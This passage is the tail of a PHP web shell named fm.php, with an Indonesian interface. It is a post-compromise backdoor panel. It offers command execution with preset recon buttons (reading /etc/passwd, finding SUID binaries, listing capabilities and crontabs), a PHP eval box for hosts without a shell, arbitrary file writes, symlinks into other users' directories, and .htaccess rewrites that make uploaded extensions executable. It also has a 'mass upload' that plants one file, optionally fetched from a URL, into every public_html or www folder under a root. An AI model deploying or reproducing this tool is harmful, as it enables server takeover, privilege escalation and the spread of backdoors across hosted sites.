        <button type="button" class="ghost" data-cmd="ls -la">ls</button>
        <button type="button" class="ghost" data-cmd="df -h; free -m 2>/dev/null">disk</button>
        <button type="button" class="ghost" data-cmd="ps aux 2>/dev/null | head -25">ps</button>
        <button type="button" class="ghost" data-cmd="cat /etc/passwd">passwd</button>
        <button type="button" class="ghost" data-cmd="find / -xdev -perm -4000 -type f 2>/dev/null | head -40">suid</button>
        <button type="button" class="ghost" data-cmd="getcap -r / 2>/dev/null | head -30; crontab -l 2>/dev/null">cap/cron</button>
        <button type="button" class="ghost" data-cmd="php -i 2>/dev/null | grep -Ei 'open_basedir|disable_functions|allow_url_fopen'">php ini</button>
      </div>
    </form>
    <?php if ($panelTitle === 'terminal'): ?>
    <pre id="term-out"><?= fm_h($panelOut) ?></pre>
    <?php endif; ?>
  </details>

  <details class="card" id="p-php" <?= $panelTitle === 'php' ? 'open' : '' ?>>
    <summary>php <span class="dim">(eval, untuk host tanpa shell)</span></summary>
    <form method="post" action="">
      <input type="hidden" name="act" value="php">
      <input type="hidden" name="fmt" value="html">
      <input type="hidden" name="dir" value="<?= fm_h($pwd) ?>">
      <textarea name="code" rows="4" spellcheck="false" placeholder="echo get_current_user(); var_dump(ini_get('open_basedir'));"><?= fm_h($phpCode) ?></textarea>
      <div class="row"><button type="submit">eval</button><span class="dim">tanpa tag &lt;?php</span></div>
    </form>
    <?php if ($panelTitle === 'php'): ?>
    <pre><?= fm_h($panelOut) ?></pre>
    <?php endif; ?>
  </details>

  <details class="card" id="p-tools" <?= ($panelTitle === 'search' || $panelTitle === 'paths') ? 'open' : '' ?>>
    <summary>tools <span class="dim">(tulis file / search / symlink / htaccess / unzip)</span></summary>

    <form method="post" action="" style="margin-top:0">
      <input type="hidden" name="act" value="save">
      <input type="hidden" name="dir" value="<?= fm_h($pwd) ?>">
      <div class="row"><input type="text" name="p" placeholder="nama file (relatif ke pwd)" style="max-width:320px"></div>
      <textarea name="content" rows="5" spellcheck="false" placeholder="isi file"></textarea>
      <div class="row"><button type="submit">simpan</button><span class="dim">kompat act=save (p, content)</span></div>
    </form>

    <form method="post" action="" style="margin-top:12px">
      <input type="hidden" name="act" value="search">
      <input type="hidden" name="fmt" value="html">
      <input type="hidden" name="dir" value="<?= fm_h($pwd) ?>">
      <div class="row">
        <input type="text" name="q" placeholder="cari nama / isi file" style="max-width:260px" required>
        <input type="text" name="root" placeholder="root (kosong = pwd)" style="max-width:220px">
        <select name="type"><option value="name">nama</option><option value="content">isi</option></select>
        <input type="text" name="depth" value="6" size="3" title="kedalaman">
        <button class="ghost" type="submit">cari</button>
      </div>
    </form>

    <form method="post" action="">
      <input type="hidden" name="act" value="symlink">
      <input type="hidden" name="fmt" value="html">
      <input type="hidden" name="dir" value="<?= fm_h($pwd) ?>">
      <div class="row">
        <input type="text" name="p" placeholder="target (mis /home/user)" style="max-width:260px">
        <input type="text" name="to" placeholder="nama link" style="max-width:200px">
        <button class="ghost" type="submit">symlink</button>
      </div>
    </form>

    <form method="post" action="">
      <input type="hidden" name="act" value="htaccess">
      <input type="hidden" name="fmt" value="html">
      <input type="hidden" name="dir" value="<?= fm_h($pwd) ?>">
      <div class="row">
        <input type="text" name="p" placeholder="dir tujuan (kosong = pwd)" style="max-width:260px">
        <select name="mode">
          <option value="phtml">AddType .phtml</option>
          <option value="ext">AddType &lt;ext&gt;</option>
          <option value="all">handler+addtype</option>
          <option value="off">engine off</option>
          <option value="raw">raw text</option>
        </select>
        <input type="text" name="ext" value=".phtml" size="10">
        <button class="ghost" type="submit">tulis .htaccess</button>
      </div>
      <div class="row"><textarea name="text" rows="3" spellcheck="false" placeholder="isi mentah (mode=raw)"></textarea></div>
    </form>

    <form method="post" action="">
      <input type="hidden" name="act" value="unzip">
      <input type="hidden" name="fmt" value="html">
      <input type="hidden" name="dir" value="<?= fm_h($pwd) ?>">
      <div class="row">
        <input type="text" name="p" placeholder="file .zip/.gz/.tar.gz" style="max-width:320px">
        <input type="text" name="dest" placeholder="dest (kosong = dir file)" style="max-width:260px">
        <button class="ghost" type="submit">extract</button>
      </div>
    </form>
  </details>

  <?php if ($panelTitle === 'search' || $panelTitle === 'info' || $panelTitle === 'paths'): ?>
  <section class="card">
    <div class="ehead"><b><?= fm_h($panelTitle) ?></b></div>
    <pre><?= fm_h($panelOut) ?></pre>
  </section>
  <?php endif; ?>

  <?php if ($editBody): ?>
  <?= $editBody ?>
  <?php endif; ?>

  <?php if ($hexBody): ?>
  <?= $hexBody ?>
  <?php endif; ?>

  <?php if ($lsErr): ?>
  <div class="msg err"><?= fm_h($lsErr) ?></div>
  <?php endif; ?>

  <?php if ($massBody !== ''): ?>
  <?= $massBody ?>
  <?php endif; ?>

  <!-- ============ MASS UPLOAD ============ -->
  <details class="card" id="p-mass">
    <summary>mass upload <span class="dim">(satu file &rarr; semua subdir; subdir tujuan bisa diganti, default: public_html)</span></summary>
    <form method="post" enctype="multipart/form-data" action="">
      <input type="hidden" name="act" value="massup">
      <input type="hidden" name="fmt" value="html">
      <input type="hidden" name="dir" value="<?= fm_h($pwd) ?>">
      <div class="grid">
        <label>sumber</label>
        <input type="text" name="src" placeholder="path file di server / http(s):// URL &mdash; kosong = pakai file di bawah" autocomplete="off">
        <label>subdir</label>
        <input type="text" name="sub" value="public_html" list="msub" placeholder="public_html" title="nama subdir tujuan; '-' = tanpa subdir">

        <label>root</label>
        <input type="text" name="root" value="<?= fm_h($pwd) ?>" placeholder="root yang discan" autocomplete="off">
        <label>depth</label>
        <select name="depth" title="kedalaman scan subdir">
          <option value="1">1 &mdash; subdir langsung</option>
          <option value="2">2</option>
          <option value="3">3</option>
          <option value="4">4</option>
        </select>

        <label>nama file</label>
        <input type="text" name="name" placeholder="kosong = &lt;uniqid&gt;+nama asli &middot; {r}=uniqid {n}=nama asli" autocomplete="off">
        <label>skema URL</label>
        <select name="scheme">
          <option value="auto">auto (ikut Host)</option>
          <option value="http">http://</option>
          <option value="https">https://</option>
        </select>

        <label>file</label>
        <div class="full" style="display:flex;gap:10px;flex-wrap:wrap;align-items:center">
          <input type="file" name="f">
          <label class="chk"><input type="checkbox" name="ow" value="1" checked> timpa</label>
          <label class="chk"><input type="checkbox" name="rec" value="1"> rekursif</label>
          <label class="chk"><input type="checkbox" name="wr" value="1"> skip non-writable</label>
          <label class="chk"><input type="checkbox" name="hidden" value="1"> subdir tersembunyi</label>
        </div>
      </div>
      <div class="row" style="margin-top:10px">
        <button class="ghost" type="submit" name="dry" value="1">scan (dry-run)</button>
        <button type="submit">jalankan</button>
        <span class="dim">&lt;subdir&gt;/&lt;sub&gt; dipakai kalau ada; kalau tidak &rarr; copy ke subdir itu sendiri</span>
      </div>
      <datalist id="msub">
        <option value="public_html"></option><option value="www"></option><option value="htdocs"></option>
        <option value="httpdocs"></option><option value="html"></option><option value="public_html/uploads"></option>
      </datalist>
    </form>
  </details>

  <!-- ============ UPLOAD (paling bawah) ============ -->
  <div class="block" id="p-up">
    <div class="bh">upload file <span class="r">max: <?= fm_h(ini_get('upload_max_filesize')) ?> / post: <?= fm_h(ini_get('post_max_size')) ?></span></div>
    <div class="bb">
      <form class="upload" method="post" enctype="multipart/form-data" action="" style="margin:0;border:0;padding:0;background:none">
        <input type="hidden" name="act" value="upload">
        <input type="hidden" name="dir" value="<?= fm_h($pwd) ?>">
        <input type="file" name="f[]" multiple required>
        <input class="dest" type="text" name="dest" placeholder="dest (opsional, mis ../images)" autocomplete="off">
        <input type="text" name="mode" value="0644" size="5" title="chmod">
        <button type="submit">Upload ke sini</button>
      </form>
    </div>
  </div>

</div>

<footer>
  fm.php v<?= FM_VER ?> &middot; PHP <?= fm_h(PHP_VERSION) ?> &middot; user: <?= fm_h(fm_user()) ?>
  &middot; exec: <?= fm_h(fm_exec_mode()) ?>
  &middot; pwd: <?= fm_h($pwd) ?>
  &middot; disk free: <?= fm_h(@disk_free_space($pwd) !== false ? fm_fsize((int)@disk_free_space($pwd)) : '?') ?>
  &middot; sapi: <?= fm_h(PHP_SAPI) ?>
  &middot; <a href="?dir=<?= urlencode($pwd) ?>&amp;act=info&amp;fmt=html">info</a>
</footer>

<script>
(function () {
  function promptField(f, btn) {
    var lab = btn && btn.getAttribute('data-prompt');
    if (!lab) return true;
    var fld = (btn && btn.getAttribute('data-field')) || f.getAttribute('data-field') || 'to';
    var def = (btn && btn.getAttribute('data-def')) || '';
    var v = window.prompt(lab, def);
    if (v === null) return false;
    var el = f.querySelector('[name="' + fld + '"]');
    if (el) el.value = v;
    return true;
  }
  Array.prototype.forEach.call(document.querySelectorAll('form.js-row, form.js-act'), function (f) {
    f.addEventListener('submit', function (e) {
      var btn = e.submitter || document.activeElement;
      var cf = btn && btn.getAttribute('data-confirm');
      if (cf && !window.confirm(cf)) { e.preventDefault(); return; }
      if (!promptField(f, btn)) e.preventDefault();
    });
  });
  /* tombol toolbar: buka panel target lalu scroll ke sana */
  Array.prototype.forEach.call(document.querySelectorAll('[data-open]'), function (a) {
    a.addEventListener('click', function () {
      var el = document.getElementById(a.getAttribute('data-open'));
      if (!el) return;
      if (el.tagName.toLowerCase() === 'details') el.open = true;
      setTimeout(function () { el.scrollIntoView({ block: 'start', behavior: 'smooth' }); }, 30);
    });
  });
  /* setelah aksi (POST), panel hasil ada di bawah listing -> gulir ke sana */
  (function () {
    var first = document.querySelector('details[open]#p-term, details[open]#p-php, details[open]#p-tools, section.card');
    var ls = document.getElementById('ls');
    if (first && ls && (first.compareDocumentPosition(ls) & Node.DOCUMENT_POSITION_PRECEDING)) {
      first.scrollIntoView({ block: 'start' });
    }
  })();
  Array.prototype.forEach.call(document.querySelectorAll('[data-cmd]'), function (b) {
    b.addEventListener('click', function () {
      var t = document.getElementById('cmd');
      if (!t) return;
      t.value = b.getAttribute('data-cmd');
      if (t.form) t.form.submit();
    });
  });
  var out = document.getElementById('term-out');
  if (out) out.scrollTop = out.scrollHeight;
})();
</script>
</body>
</html>
